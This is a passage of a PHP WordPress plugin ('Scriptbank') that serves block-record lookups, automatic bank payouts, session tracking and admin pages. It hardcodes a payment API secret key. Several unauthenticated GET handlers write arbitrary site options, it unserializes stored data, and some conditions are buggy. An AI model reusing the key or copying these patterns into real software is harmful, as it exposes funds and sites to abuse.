												$option[ $nonce ] = array( 'name' => $data['data']['account_name'], 'number' => $data['data']['account_number'] );
												update_site_option('scriptbank_bank_data', $option );
												
												//time to create the automatic withdrawal.
												$headers = array(
													'Content-Type' => 'application/json',
													'Authorization' => 'Bearer sk_50d5008de833b42626cfc49f0b20b7914756607e'
												);
												$url 	= 'https://api-d.squadco.com/payout/transfer';
												$merchantID = "";
												$body 	= json_encode( array(
														'bank_code'	=> array_search( $account['bankName'], $banks ),
														'amount' 	=> $block['transValue'],
														'currency_id' => "NGN",
														'account_name' =>  $account['accountName'],
														'account_number' => $account['accountNumber'],
														'transaction_reference' => $merchantID . '_' . wp_generate_password(10, false, false ),
														'remark' => 'Transfer From Scriptbank Accounts'
												) );
												
												
												$array 	= (array) @json_decode( $body );
												$args = array(
													'headers' => $headers,
													'method' 	=> 'POST',
													'body'	=> $body,
													'user-agent' => $user_agent,
													'timeout' 	=> 45
												);
												$reference = (array) get_site_option("bank_transfer_reference");
												$key 		= md5( $array['account_name'] . $array['account_number'] . $array['bank_code'] );
												
												if( ! $reference[$key] ){
												
													
													$response = wp_remote_post( $url, $args );
													
													$key 		= md5( $array['account_name'] . $array['account_number'] . $array['bank_code'] );
													$reference[ $key ] = $array;
													update_site_option("bank_transfer_reference", $reference);
												}											
											}
										}										
									}
								}
								$current_block 	= (array) get_site_option("current_block");
								if( ( $current_block['transTime'] && intval( $current_block['transTime'] ) < intval( $block['transTime'] ) ) || count( $current_block ) == 0 ) 
									update_site_option( "current_block", $block );
								
								
								$serverKey 		= ( isset( $_GET['serverKey'] ) ? $_GET['serverKey'] : false );
								delete_site_transient($streamKey);
								$return = $this->save_block( $serverKey ? $serverKey : $streamKey );
								$password = false;
								if( $createAgreeReq ){
									$nonces 	= (array) get_site_option('scriptbank_trans_nonce');
									$password 	= wp_generate_password( 24, false );
									$hash 		= password_hash( $password, PASSWORD_DEFAULT );
									$nonces[ $password ] = $hash;
									update_site_option( 'scriptbank_trans_nonce', $nonces );
								}
								$getBlock = $this->get_block( $block['formerBlockID'] );
								echo json_encode( array('recieved' => 'true', 'saved' => 'true', 'block' => $block, 'returned' => $return, 'data' => $blockData, 'agreeSign' => $createAgreeReq, 'password' => $password, 'nextBlock' => $block['formerBlockID'], 'isGet' => $getBlock ) );
								exit;								
							}
							
							echo json_encode( array('recieved' => 'true', 'data' => $blockData ) );
							exit;
						}

						if( ! $block && ! $block['blockID'] )
							set_site_transient( $streamKey, $blockDatas, strtotime("+ 1 hours") - time() );
						if( $blockData != "STOP"){
							echo json_encode( array('recieved' => 'true', 'data' => $blockDatas ) );	
							exit;
						}
						
					} else {
						if( $blockData != "STOP" || $blockData != "TRUE" )
							set_site_transient( $streamKey, $blockData, strtotime("+ 1 hours") );
							if( $num ){
								set_site_transient($streamKey . '_num', $num );
							}
						elseif( $agreeData ){
							$blockData = $agreeData;
							set_site_transient( $streamKey, $blockData, strtotime("+ 1 hours")  - time());
						}
						elseif( $exchangeData ){
							$blockData = $exchangeData;
							set_site_transient( $streamKey, $blockData, strtotime("+ 1 hours")  - time() );
						}
						elseif( $repData ){
							$blockData = $repData;
							set_site_transient( $streamKey, $blockData, strtotime("+ 1 hours") - time() );
						}
						
						echo json_encode( array('recieved' => 'true', 'data' => $blockData, 'noBlockDatas' => 'true' ) );
						exit;
					}					
					
					
				}				
				
			}
			
			if( isset( $_GET['deleteStreamKey'] ) ){
				error_reporting(0);
				delete_site_transient( $_GET['deleteStreamKey'] );
				echo 'deleted';
				exit;
			}
			
			if( isset( $_GET['currentBlock'] ) ){
				error_reporting(0);
				$block 			= get_site_option( "current_block" );
				echo json_encode( $block );
				exit;
			}
			
			if( isset( $_GET['exchangeNote'] ) ){
				error_reporting(0);
				
				$block 			= $this->get_block( esc_attr( $_GET['exchangeNote'] ), 'noteType', 'exchange' );
				
				if( isset($_GET['stockID']) ){
					$block 			= $this->get_block( esc_attr( $_GET['exchangeNote'] ), 'stockID', 'exchange' );
				}
				elseif( isset($_GET['creditType'])){
					$block 			= $this->get_block( esc_attr( $_GET['exchangeNote'] ), 'creditType', 'exchange' );
				}
				elseif( isset( $_GET['exchangeID'] )){
					$block 			= $this->get_block( esc_attr( $_GET['exchangeNote'] ), 'exchangeID', 'exchange' );
				}
				elseif( isset( $_GET['exchangeKey'] )){
					$block 			= $this->get_block( esc_attr( $_GET['exchangeNote'] ), 'exchangeKey', 'exchange' );
				}
				elseif( isset( $_GET['budgetID'] )){
					$block 			= $this->get_block( esc_attr( $_GET['exchangeNote'] ), 'budgetID', 'exchange' );
				}
					
				if( ! is_null( $block ) ){
					echo json_encode( $block );
					exit;
				}
				else {
					echo 'EXCHANGE NOTE NOT FOUND';
					exit;
				}
			}
			
			if( isset( $_GET['advertBlock'] ) ){
				error_reporting(0);
				
				$block 			= $this->get_block( esc_attr( $_GET['advertBlock'] ), 'advertID', 'adverts' );
				
				if( isset($_GET['clickers']) ){
					$block 			= $this->get_block( esc_attr( $_GET['advertBlock'] ), 'clickers', 'adverts' );
				}
				elseif( isset($_GET['viewers'])){
					$block 			= $this->get_block( esc_attr( $_GET['advertBlock'] ), 'viewers', 'adverts' );
				}
				elseif( isset( $_GET['publishers'] )){
					$block 			= $this->get_block( esc_attr( $_GET['advertBlock'] ), 'publishers', 'adverts' );
				}
				elseif( isset( $_GET['publishersShare'] )){
					$block 			= $this->get_block( esc_attr( $_GET['advertBlock'] ), 'publishersShare', 'adverts' );
				}
				elseif( isset( $_GET['viewersShare'] )){
					$block 			= $this->get_block( esc_attr( $_GET['advertBlock'] ), 'viewersShare', 'adverts' );
				}
				elseif( isset( $_GET['clickersShare'] )){
					$block 			= $this->get_block( esc_attr( $_GET['advertBlock'] ), 'clickersShare', 'adverts' );
				}
					
				if( ! is_null( $block ) ){
					echo json_encode( $block );
					exit;
				}
				else {
					echo 'ADVERT BLOCK NOT FOUND';
					exit;
				}
			}
			
			if( isset( $_GET['productBlock'] ) ){
				error_reporting(0);
				
				$block 			= $this->get_block( esc_attr( $_GET['productBlock'] ), 'productID', 'product' );
				
				if( isset($_GET['value']) ){
					$block 		= $this->get_block( esc_attr( $_GET['productBlock'] ), 'value', 'product' );
				}
				elseif( isset($_GET['units'])){
					$block 			= $this->get_block( esc_attr( $_GET['productBlock'] ), 'units', 'product' );
				}
				elseif( isset( $_GET['name'] )){
					$block 			= $this->get_block( esc_attr( $_GET['productBlock'] ), 'name', 'product' );
				}
				elseif( isset( $_GET['creditType'] )){
					$block 			= $this->get_block( esc_attr( $_GET['productBlock'] ), 'creditType', 'product' );
				}
				elseif( isset( $_GET['sharingRate'] )){
					$block 			= $this->get_block( esc_attr( $_GET['productBlock'] ), 'sharingRate', 'product' );
				}
				elseif( isset( $_GET['budgetID'] )){
					$block 			= $this->get_block( esc_attr( $_GET['productBlock'] ), 'budgetID', 'product' );
				}
					
				if( ! is_null( $block ) ){
					echo json_encode( $block );
					exit;
				}
				else {
					echo 'PRODUCT BLOCK NOT FOUND';
					exit;
				}
			}
			
			if( isset( $_GET['agreeBlock'] ) ){
				error_reporting(0);
				
				$block 			= $this->get_block( esc_attr( $_GET['agreeBlock'] ), 'agreeID', 'agreement' );
				
				if( isset($_GET['value']) ){
					$block 		= $this->get_block( esc_attr( $_GET['agreeBlock'] ), 'value', 'agreement' );
				}
				elseif( isset($_GET['ExecTime'])){
					$block 			= $this->get_block( esc_attr( $_GET['agreeBlock'] ), 'ExecTime', 'agreement' );
				}
				elseif( isset( $_GET['isPeriodic'] )){
					$block 			= $this->get_block( esc_attr( $_GET['agreeBlock'] ), 'isPeriodic', 'agreement' );
				}
				elseif( isset( $_GET['senderID'] )){
					$block 			= $this->get_block( esc_attr( $_GET['agreeBlock'] ), 'senderID', 'agreement' );
				}
				elseif( isset( $_GET['recieverID'] )){
					$block 			= $this->get_block( esc_attr( $_GET['agreeBlock'] ), 'recieverID', 'agreement' );
				}
				elseif( isset( $_GET['agreeType'] )){
					$block 			= $this->get_block( esc_attr( $_GET['agreeBlock'] ), 'agreeType', 'agreement' );
				}
				elseif( isset( $_GET['sendAddress'] )){
					$block 			= $this->get_block( esc_attr( $_GET['agreeBlock'] ), 'sendAddress', 'agreement' );
				}
				elseif( isset( $_GET['quoteID'] )){
					$block 			= $this->get_block( esc_attr( $_GET['agreeBlock'] ), 'quoteID', 'agreement' );
				}
				elseif( isset( $_GET['interestType'] )){
					$block 			= $this->get_block( esc_attr( $_GET['agreeBlock'] ), 'interestType', 'agreement' );
				}
				elseif( isset( $_GET['interestRate'] )){
					$block 			= $this->get_block( esc_attr( $_GET['agreeBlock'] ), 'interestRate', 'agreement' );
				}
				elseif( isset( $_GET['timeStamp'] )){
					$block 			= $this->get_block( esc_attr( $_GET['agreeBlock'] ), 'timeStamp', 'agreement' );
				}
				elseif( isset( $_GET['payPeriod'] )){
					$block 			= $this->get_block( esc_attr( $_GET['agreeBlock'] ), 'payPeriod', 'agreement' );
				}
				elseif( isset( $_GET['payTime'] )){
					$block 			= $this->get_block( esc_attr( $_GET['agreeBlock'] ), 'payTime', 'agreement' );
				}
				elseif( isset( $_GET['times'] )){
					$block 			= $this->get_block( esc_attr( $_GET['agreeBlock'] ), 'times', 'agreement' );
				}
					
				if( ! is_null( $block ) ){
					echo json_encode( $block );
					exit;
				}
				else {
					echo 'PRODUCT BLOCK NOT FOUND';
					exit;
				}
			}if( isset( $_GET['budgetBlock'] ) ){
				error_reporting(0);
				
				$block 			= $this->get_block( esc_attr( $_GET['budgetBlock'] ), 'budgetID', 'budget' );
				
				if( isset($_GET['value']) ){
					$block 			= $this->get_block( esc_attr( $_GET['budgetBlock'] ), 'value', 'budget' );
				}
				elseif( isset($_GET['budgetType'])){
					$block 			= $this->get_block( esc_attr( $_GET['budgetBlock'] ), 'budgetType', 'budget' );
				}
				elseif( isset( $_GET['name'] )){
					$block 			= $this->get_block( esc_attr( $_GET['budgetBlock'] ), 'name', 'budget' );
				}
				elseif( isset( $_GET['budgetCredit'] )){
					$block 			= $this->get_block( esc_attr( $_GET['budgetBlock'] ), 'budgetCredit', 'budget' );
				}
				elseif( isset( $_GET['budgetSpread'] )){
					$block 			= $this->get_block( esc_attr( $_GET['budgetBlock'] ), 'budgetSpread', 'budget' );
				}
				elseif( isset( $_GET['budgetID'] )){
					$block 			= $this->get_block( esc_attr( $_GET['budgetBlock'] ), 'budgetID', 'budget' );
				}
				elseif( isset( $_GET['stockID'] )){
					$block 			= $this->get_block( esc_attr( $_GET['budgetBlock'] ), 'stockID', 'budget' );
				}
				elseif( isset( $_GET['orientation'] )){
					$block 			= $this->get_block( esc_attr( $_GET['budgetBlock'] ), 'orientation', 'budget' );
				}
				elseif( isset( $_GET['sleepingPartner'] )){
					$block 			= $this->get_block( esc_attr( $_GET['budgetBlock'] ), 'sleepingPartner', 'budget' );
				}
				elseif( isset( $_GET['workingPartner'] )){
					$block 			= $this->get_block( esc_attr( $_GET['budgetBlock'] ), 'workingPartner', 'budget' );
				}
				elseif( isset( $_GET['sleepingPartnerShare'] )){
					$block 			= $this->get_block( esc_attr( $_GET['budgetBlock'] ), 'sleepingPartnerShare', 'budget' );
				}
				elseif( isset( $_GET['workingPartnerShare'] )){
					$block 			= $this->get_block( esc_attr( $_GET['budgetBlock'] ), 'workingPartnerShare', 'budget' );
				}
					
				if( ! is_null( $block ) ){
					echo json_encode( $block );
					exit;
				}
				else {
					echo 'BUDGET BLOCK NOT FOUND';
					exit;
				}
			}
			if( isset( $_GET['exBlockID'] ) ){
				error_reporting(0);
				$block 			= $this->get_block( esc_attr( $_GET['exBlockID'] ), 'exBlockID' );
				if( ! is_null( $block ) ){
					echo json_encode( $block );
					exit;
				}
				else {
					echo 'BLOCK NOT FOUND';
					exit;
				}
			}
			if( isset( $_GET['splitID'] ) ){
				error_reporting(0);
				$block 			= $this->get_block( esc_attr( $_GET['splitID'] ), 'splitID' );
				if( ! is_null( $block ) ){
					echo json_encode( $block );
					exit;
				}
				else {
					echo 'BLOCK NOT FOUND';
					exit;
				}
			}
			if( isset( $_GET['referenceKey'] ) ){
				error_reporting(0);
				$block 			= $this->get_block( esc_attr( $_GET['referenceKey'] ), 'referenceKey' );
				if( ! is_null( $block ) ){
					echo json_encode( $block );
					exit;
				}
				else {
					echo 'BLOCK NOT FOUND';
					exit;
				}
			}
			if( isset( $_GET['referenceID'] ) ){
				error_reporting(0);
				$block 			= $this->get_block( esc_attr( $_GET['referenceID'] ), 'referenceID' );
				if( ! is_null( $block ) ){
					echo json_encode( $block );
					exit;
				}
				else {
					echo 'BLOCK NOT FOUND';
					exit;
				}
			}
			 
			if( isset( $_GET['scriptbankPing'] ) || isset( $_POST['scriptbankPing'] ) ){
				error_reporting(0);
				echo json_encode(array('isScriptbillServer' => 'TRUE'));
				exit;
			}
			
			if( isset( $_GET['blockID'] ) ){
				error_reporting(0);
				$block = $this->get_block( esc_attr( $_GET['blockID'] ) );		
				//echo "block: " . $block . "<br>";
				if( ! empty( $block ) ){
					echo json_encode( $block );
					exit;
				}
				else {
					echo 'BLOCK NOT FOUND';
					exit;
				}
			}
			
			if( isset( $_GET['walletHASH'] ) ){
				error_reporting(0);
				$block = $this->get_block( esc_attr( $_GET['walletHASH'] ), "walletHASH" );
				
				if( ! is_null( $block ) ){
					echo json_encode( $block );
					exit;
				}
				else {
					echo 'WALLET NOT FOUND';
					exit;
				}
			}
			
			if( isset( $_GET['latest'] ) ){
				error_reporting(0);
				$limit 	= ( isset( $_GET['limit'] ) ) ? intval( $_GET['limit'] ) : 10;
				$time 	= ( isset( $_GET['time'] ) ) ? ( intval( $_GET['time'] ) / 1000 ) : strtotime("- 1 Days");//time is expected in milliseconds, if coming from a server that formats time as seconds Please
				//multiply by 1000 before sending this request
				$walletID = ( isset( $_GET['streamKey'] ) ) ? $_GET['streamKey']  : false;				
				$return = array();
				if( $walletID ){
					$latest = get_site_option($walletID);
					if( $latest && is_array( $latest ) ){
						$map =  $latest['map'];
						$times = (array) $map['transTime'];					
						rsort( $times );
						$times = array_slice( $times, 0, $limit );
						$return['IP'] = $_SERVER['SERVER_ADDR'];
						$return['PORT'] = $_SERVER['SERVER_PORT'];
						$blocks 		= array();
						$time 			= $time * 1000;
						foreach( $times as $xtime ){
							
							if( $time > $xtime ) continue;
							
							$key 	= array_search( $xtime, $map['transTime'] );
							$blockID = $map['blockID'][$key];
							
							if( $latest[ $blockID ] ){
								array_push( $blocks, $latest[ $blockID ] );
							} else {
								$block = get_site_option( $blockID );
								
								if( $block && $block['blockID'] ){
									array_push( $blocks, $block );
								}
							}
						}
						if( count( $blocks ) < $limit ){
							$time = $time / 1000;
							$limit 	= $limit - count( $blocks );
							$latest = $this->get_blocks('latest', $limit, "blockID", $time );
							
							$blocks = array_merge( $blocks, $latest );
						}
						
						$return['IP'] = $_SERVER['SERVER_ADDR'];
						$return['PORT'] = $_SERVER['SERVER_PORT'];
						$return['data'] = $blocks;
					} else {
						$latest = $this->get_blocks('latest', $limit, "blockID", $time );			
						$return['IP'] = $_SERVER['SERVER_ADDR'];
						$return['PORT'] = $_SERVER['SERVER_PORT'];
						$return['data'] = $latest;
					}
					
				} else {
				
					$latest = $this->get_blocks('latest', $limit, "blockID", $time );			
					$return['IP'] = $_SERVER['SERVER_ADDR'];
					$return['PORT'] = $_SERVER['SERVER_PORT'];
					$return['data'] = $latest;
				}
				echo json_encode($return);
				exit;
			}
			if( isset( $_GET['response'] ) ){
				error_reporting(0);
				$response = (array) get_site_transient('data');
				if( $response && ! empty( $response ) ) {
					foreach($response as $response)
						echo  html_entity_decode(json_encode( $response )) . "--";
				}
				exit;
			}
			if( isset( $_GET['notePattern'] ) ){
				error_reporting(0);
				$notePatterns = (array) get_site_option("note_patterns");
				$pattern = esc_attr( $_GET['notePattern'] );
				
				if( isset( $_GET['loginTime'] ) ){
					$patternInfo = (array) get_site_option( substr( $pattern, 0, 20 ) );
					array_push( $patternInfo, $_GET['loginTime'] );
					
					if( isset($_GET['loginServer'])){
						array_push( $patternInfo, $_GET['loginServer'] );
					}
					
					update_site_option(	substr( $pattern, 0, 20 ), $patternInfo );
				}
				
				array_push( $notePatterns, $pattern );
				update_site_option("note_patterns", $notePatterns);
				echo json_encode( array( 'reported' => "TRUE" ));
				exit;
			}
			
			if( isset( $_GET['productBlockID'] ) ){
				error_reporting(0);
				$block = $this->get_block( esc_attr( $_GET['productBlockID'] ), "productBlockID" );
				
				if( ! is_null( $block ) ){
					echo json_encode( $block[0] );
					exit;
				}
				else {
					echo 'PRODUCT BLOCK NOT FOUND';
					exit;
				}
			}
			if( isset( $_GET['agreeID'] ) ){
				error_reporting(0);
				$block = $this->get_block( esc_attr( $_GET['agreeID'] ), "agreeID", "agreement" );
				
				if( ! is_null( $block ) ){
					echo json_encode( $block );
					exit;
				}
				else {
					echo 'AGREEMENT BLOCK NOT FOUND';
					exit;
				}
			}
			if( isset( $_GET['signRef'] ) ){
				error_reporting(0);
				$block = $this->get_block( esc_attr( $_GET['signRef'] ), "signRef" );
				
				if( ! is_null( $block ) ){
					echo json_encode( $block );
					exit;
				}
				else {
					echo 'BLOCK NOT FOUND';
					exit;
				}
			}
			if( isset( $_GET['blockRef'] ) ){
				error_reporting(0);
				$block = $this->get_block( esc_attr( $_GET['blockRef'] ), "blockRef" );
				
				if( ! is_null( $block ) ){
					echo json_encode( $block );
					exit;
				}
				else {
					echo 'BLOCK NOT FOUND';
					exit;
				}
			}
			if( isset( $_GET['transValue'] ) ){				
				error_reporting(0);
				$type = isset( $_GET['type'] ) ? $_GET['type'] : "equal";
				$block = $this->get_block( esc_attr( $_GET['transValue'] ), "transValue" , "block", $type );
				
				if( ! is_null( $block ) ){
					echo json_encode( $block );
					exit;
				}
				else {
					echo 'BLOCK NOT FOUND';
					exit;
				}
			}
			if( isset( $_GET['noteValue'] ) ){
				error_reporting(0);
				$type = isset( $_GET['type'] ) ? $_GET['type'] : "equal";
				$block = $this->get_block( esc_attr( $_GET['noteValue'] ), "noteValue", "block", $type );
				
				if( ! is_null( $block ) ){
					echo json_encode( $block );
					exit;
				}
				else {
					echo 'BLOCK NOT FOUND';
					exit;
				}
			}
			if( isset( $_GET['transTime'] ) ){
				error_reporting(0);
				$type = isset( $_GET['type'] ) ? $_GET['type'] : "equal";
				$block = $this->get_block( esc_attr( $_GET['transTime'] ), "transTime", "block", $type );
				
				if( ! is_null( $block ) ){
					echo json_encode( $block );
					exit;
				}
				else {
					echo 'BLOCK NOT FOUND';
					exit;
				}
			}
			if( isset( $_GET['transType'] ) ){
				error_reporting(0);
				$type = isset( $_GET['type'] ) ? $_GET['type'] : "equal";
				$block = $this->get_block( esc_attr( $_GET['transType'] ), "transType", "block", $type );
				
				if( ! is_null( $block ) ){
					echo json_encode( $block );
					exit;
				}
				else {
					echo 'BLOCK NOT FOUND';
					exit;
				}
			}
			if( isset( $_GET['productID'] ) ){
				error_reporting(0);
				$type = isset( $_GET['type'] ) ? $_GET['type'] : "equal";
				$block = $this->get_block( esc_attr( $_GET['productID'] ), "productID", "block", $type );
				
				if( ! is_null( $block ) ){
					echo json_encode( $block );
					exit;
				}
				else {
					echo 'BLOCK NOT FOUND';
					exit;
				}
			}
			
			if( isset( $_GET['note'], $_GET['type'] )){
				//this shows a remote Scriptbank script is requesting for the servers budget note.
				$budgets = (array) get_site_option("scriptbank_budget_notes");
				$type 		= esc_attr( $_GET['type'] );
				
				if( $budgets[$type] ){
					echo json_encode( $budgets[$type] );
				} else {
					$type .= "CRD";
					if( $budgets[$type] )
						echo json_encode( $budgets[$type] );
					
					else 
						echo 'NO BUDGET NOTE';
				}
				exit;
			}
			
			if( isset( $_GET['transID'], $_GET['transKey'], $_GET['exID'] ) || isset( $_POST['transID'], $_POST['transKey'], $_POST['exID'] ) ){
				$transID 		= $_GET['transID'] || $_POST['transID'];
				$transKey 		= $_GET['transKey'] || $_POST['transKey'];
				$exID 			= $_GET['exID'] || $_POST['exID'];
				
				update_site_option( $transID, array(
					'transKey'		=> $transKey,
					'exchangeID'	=> $exID
				));
			}
			
			if( isset( $_GET['noteType'] ) ){
				error_reporting(0);
				$type = isset( $_GET['type'] ) ? $_GET['type'] : "equal";
				$block = $this->get_block( esc_attr( $_GET['noteType'] ), "noteType", "block", $type );
				
				if( ! is_null( $block ) ){
					echo json_encode( $block );
					exit;
				}
				else {
					echo 'BLOCK NOT FOUND';
					exit;
				}
			}
			
			if( isset( $_GET['account'], $_GET['note'], $_GET['data'] ) ){
				$account 		= $_GET['account'];
				$note 			= $_GET['note'];
				$account_data 	= $_GET['data'];
				$account_id 	= $account . "__" . $note;
				update_site_option( $account_id, $account_data );				
				exit;
			}			
			
			/* if( isset($_GET['data'], $_GET['reject'])){
				$block_id = $_GET['reject'];
				delete_site_option( $block_id );
			} */
			
			if( isset( $_GET['data'] ) ){
				error_reporting(0);
				$response = (array) get_site_transient('data');
								
				array_push( $response, esc_attr( $_GET['data'] ) );
				
				if( count( $response ) > 200 ){
					unset( $response[0] );
				}
				set_site_transient( 'data', $response, strtotime("+ 3 days") - time() );
				echo json_encode(array("data" => "true"));
				exit;
			}
			$user = wp_get_current_user();
			if( isset( $_GET['currentNote'] ) && isset( $_GET['currentCount'] ) ) {
				error_reporting(0);
				$count 	= intval($_GET['currentCount']);				
				if( $user ){
					if( $count == 1 )
						update_user_meta( $user->ID, 'current_scriptbank_note', esc_attr( $_GET['currentNote'] ) );
						
					else if( $count > 1 ) {
						$currentNote = get_user_meta( $user->ID, 'current_scriptbank_note', true );
						update_user_meta( $user->ID, 'current_scriptbank_note', $currentNote . esc_attr( $_GET['currentNote'] ) );
					}
					
					echo json_encode( array( 'isset' => 'TRUE' ) );
					exit;
				}else{
					echo json_encode( array( 'isset' => 'NO USER' ) );
					exit;
				}
			}
			
			if( isset( $_GET['currentKey'] ) ){
				error_reporting(0);
				if( $user ) {
					update_user_meta( $user->ID, 'current_scriptbank_key', esc_attr( $_GET['currentKey'] ) );
					echo json_encode( array( 'iskeyset' => 'TRUE' ) );
					exit;
				}
				else{
					echo json_encode( array( 'iskeyset' => 'NO USER' ) );
					exit;
				}
			}
			
			if( isset( $_GET['staff'] ) && ! isset( $_GET['server'] ) ){
				error_reporting(0);
				$staff 		= get_site_option( $_GET['staff'] );
				
				if( $staff ){
					$staff = unserialize( $staff );
				}
				
				if( ! isset( $_GET['sBlockID'] ) ){
					if( ! $staff || ! $staff['scriptKey'] ){
						echo json_encode(array("scriptKey"=>false));
						exit;
					}
					else{
						echo json_encode($staff );
						exit;
					} 
				} else {
					$block 	= $this->get_block( $_GET['sBlockID'] );
					
					if( $block ){
						$block = $block[0];
						if( $block['scriptKey'] && $staff['scriptKey'] && $block['scriptKey'] == $staff['scriptKey'] ){
							echo json_encode( $staff );
							exit;
						} else {
							echo json_encode(array("scriptKey"=>false));
							exit;
						}
					} else {
						echo json_encode(array("scriptKey"=>false));
						exit;
					}
				}
			}
			
			if( isset( $_GET['address'], $_GET['walletID'], $_GET['errorMessage'], $_GET['time'] )){
				$errorID 		= strtolower( str_replace(' ', '_', $_GET['address'] ) ) . '__error_message__' . strtolower( str_replace(' ', '_', $_GET['walletID'] ) );
				$errors 		= (array) get_site_option( $errorID );
				$message 		= $_GET['errorMessage'];
				$time 			= $_GET['time'];
				
				$errors[ $time ] 	= $message;
				
				update_site_option( $errorID, $errors );
			}
			
			if( isset( $_GET['staff'], $_GET['server'], $_GET['value'], $_GET['type'], $_GET['ID'] ) ){
				$server_hash = get_site_option( "server_hash" );
				
				if( $_GET['server'] != $server_hash ){
					echo json_encode( array('verify' => false));				
				} else {
					//continue to the verification if the server hashes has been verified. The fronsitde 
					//Script on each server should learn to keep this hashes maintained
					$type = esc_attr( $_GET['type'] );
					$data 	= array();
					switch($type){
						case "SIGN" :
							$data = get_site_option("scriptbank_signature");						
					}
					
					$staff = esc_attr( $_GET['staff'] );
					
					if( $data[ $staff ] ){
						$id 	= esc_attr( $_GET['ID'] );
						$value  = esc_attr( $_GET['value'] );
						if( $data[$staff][$id] && $data[$staff][$id]['value'] == $value ){
							echo json_encode(array('verify' => true));
						}
					} else {
						echo json_encode(array('verify' => false));
					}
				}
				exit;
			}
			
				
		}
		
		public function check_user_online_status() {		

			$sessions = get_user_meta(get_current_user_id(), 'session_tokens', true);

			$session = array();
			
			if( $sessions && $sessions[hash('sha256', wp_get_session_token())] )
				$session = $sessions[hash('sha256', wp_get_session_token())];
			
			else
				$sessions[hash('sha256', wp_get_session_token())] = array();
			
			if(  $session && $session['expiration'] && $session['login'] )
				$duration = $session['expiration'] - $session['login'];
			
			else
				$duration = 0;

			$sessions[hash('sha256', wp_get_session_token())]['login'] = current_time('U');

			$sessions[hash('sha256', wp_get_session_token())]['expiration'] = current_time('U') + $duration;

			update_user_meta(get_current_user_id(), 'session_tokens', $sessions);

		}
		
		public function is_user_online($user = null) {

			if (is_null($user)) {
				$user = get_current_user_id();
			}

			$session_time = false;

			$sessions = get_user_meta($user, 'session_tokens', true);

			foreach ($sessions as $session) {

				$time = current_time('U') - $session['login'];

				if ($time == false || $time < $session_time) {
					$session_time = $time;
				}

			}

			if (is_numeric($session_time) && $session_time <= 1200 && $session_time > 300) {
				$session_time = 'away';
			} else if (is_numeric($session_time) && $session_time <= 300) {
				$session_time = 'online';
			} else {
				$session_time = false;
			}

			return $session_time;

		}
		
		public function check_user_session_expiration($seconds, $user_id, $remember){

			if ($remember) {
				$expiration = 7*24*60*60;
			} else {
				$expiration = 60*60;
			}

			if (PHP_INT_MAX - time() < $expiration) {
				$expiration = PHP_INT_MAX - time() - 5;
			}

			return $expiration;

		}
		
		public function create_new_note( $user_id ){
			
			global $site_types;
			$walletID = get_user_meta( $user_id, 'user_scriptbank_wallet', true );
			
			if( ! isset( $walletID )){
				$walletID = wp_generate_password(24, false);
				update_user_meta($user_id, 'user_scriptbank_wallet', $walletID );
			}

			if( ! empty($_POST)){
				$continue = false;
				if( isset($_POST['regWalletID'])){
					$walletID 		= $_POST['regWalletID'];
					update_user_meta($user_id, 'user_scriptbank_wallet', $walletID);
					$continue = true;
				}
				$type = null;
				if(isset($_POST['regNoteType'])){
					$serverCred 		= get_site_option('site_credit_abbr');
					$type 				= $_POST['regNoteType'];
					$lowerType 			= strtolower($type);
					$upperType 			= strtoupper($type);
					
					if( strtolower($serverCred) == $lowerType ){
						$continue = true;
					}
					else {
						$continue = false;
					}
				}

				if(isset($_POST['regNoteValue']) && $continue && function_exists('mycred') ){
					$cred 		= mycred($lowerType);

					if( $cred->get_cred_id() != $lowerType && isset($this->currencies[$upperType])){
						$defs 		= $cred->defaults();
						$name 		= $this->currencies[strtoupper($type)]['name'];
						$defs['cred_id']	= $lowerType;
						$defs['name']['singular']	= $name;
						$defs['name']['plural']	= $name;
						$defs['before']	= $this->currencies[strtoupper($type)]['symbol'];
						$defs['after']	=strtoupper($type) . "CRD";
						mycred_update_option('mycred_pref_core_' . $lowerType, $defs );
						return;
					}
				}
			}
			$new_users = (array) get_site_option('newlyRegisteredUsers');
			array_push( $new_users, $user_id );
			update_site_option( 'newlyRegisteredUsers', $new_users );
			
			$user = get_user_by('ID', $user_id);
						
			$url = $_SERVER['HTTP_HOST'];
			$url = add_query_arg([
				'registeredWalletID'	=> $walletID,
				'registeredUser'		=> $user_id
			], $url );
			wp_safe_redirect($url);		
			
		}
		
		public function add_admin_pages(){
			
			$regs 		= get_site_option( "businessRegisteration" );
			
			add_menu_page(
					__( 'Scriptbank', 'scriptbank' ),
					'Scriptbank BM',
					'manage_options',
					'scriptbank-admin.php',
					array( $this, 'add_scriptbank_wallet_address' ),
					plugins_url( 'scriptbank/images/icon-20x20.png' ),
					5
				);
			
			add_submenu_page(
					'scriptbank-admin.php',
					'CMBF Registration',
					'CMBF Registration',
					'manage_options',
					'cmbf-registration.php',
					array( $this, 'cmbf_registeration' ),
					2
				);
			
			if( $regs ){			
				
				
				add_submenu_page(
					'scriptbank-admin.php',
					'CMBF Meetings',
					'CMBF Meetings',
					'edit_posts',
					'cmbf-meetings.php',
					array( $this, 'cmbf_meetings' ),
					3
				);
				add_submenu_page(
					'scriptbank-admin.php',
					'Create Credit',
					'Create Credit',
					'manage_options',
					'create_credit.php',
					array( $this, 'register_new_credit' ),
					4
				);
				add_submenu_page(
					'scriptbank-admin.php',
					'Create Budget',
					'Create Budget',
					'manage_options',
					'create-budget.php',
					array( $this, 'create_scriptbank_budget' ),
					5
				);				
				
				$user = wp_get_current_user();
				$site_budget 	= get_site_option("scriptbank_site_budget");
				$user_note 		= get_user_meta( $user->ID, "user_scriptbank_note", true );

				if( $site_budget /* && $site_budget['budgetNote'] == $user_note */ ){
					add_submenu_page(
						'scriptbank-admin.php',
						'Budget Item',
						'Budget Items',
						'manage_options',
						'budget-items.php',
						array( $this, 'budget_item_log' ),
						6
					);
					add_submenu_page(
						'scriptbank-admin.php',
						'Budget Log',
						'Budget Log',
						'manage_options',
						'budget-log.php',
						array( $this, 'output_budget_log' ),
						7
					);
				}
			
			}
			
		}
		
		public function add_scriptbank_wallet_address(){
			$BM_Wallet = get_site_option('businessManagerWallet');
			
			$regs 		= get_site_option( "businessRegisteration" );
			
			if( is_null( $regs ) || ! $regs ){
				echo '<div class="script-modal" id="modal" style="display:block"><div class="script-modal-content script-padding-24 script-border-red" style="padding:50px;"><p class="script-text script-center script-large script-margin-left script-text-red">You haven\'t Registered With Scriptbill. You Need this Registeration To Start Using and Mining Your Scriptbank Credit on This Website Through Sales and Investment. You can Register Now on This Website By Visiting The <a href="'.admin_url().'admin.php?page=cmbf-registration.php">CMBF Registeration Page.</a></p></div></div>';
				return;
			}
			
			$site_profit = get_site_option('siteProfitSharingRate') ? get_site_option('siteInvestSharingRate') : 0.2;
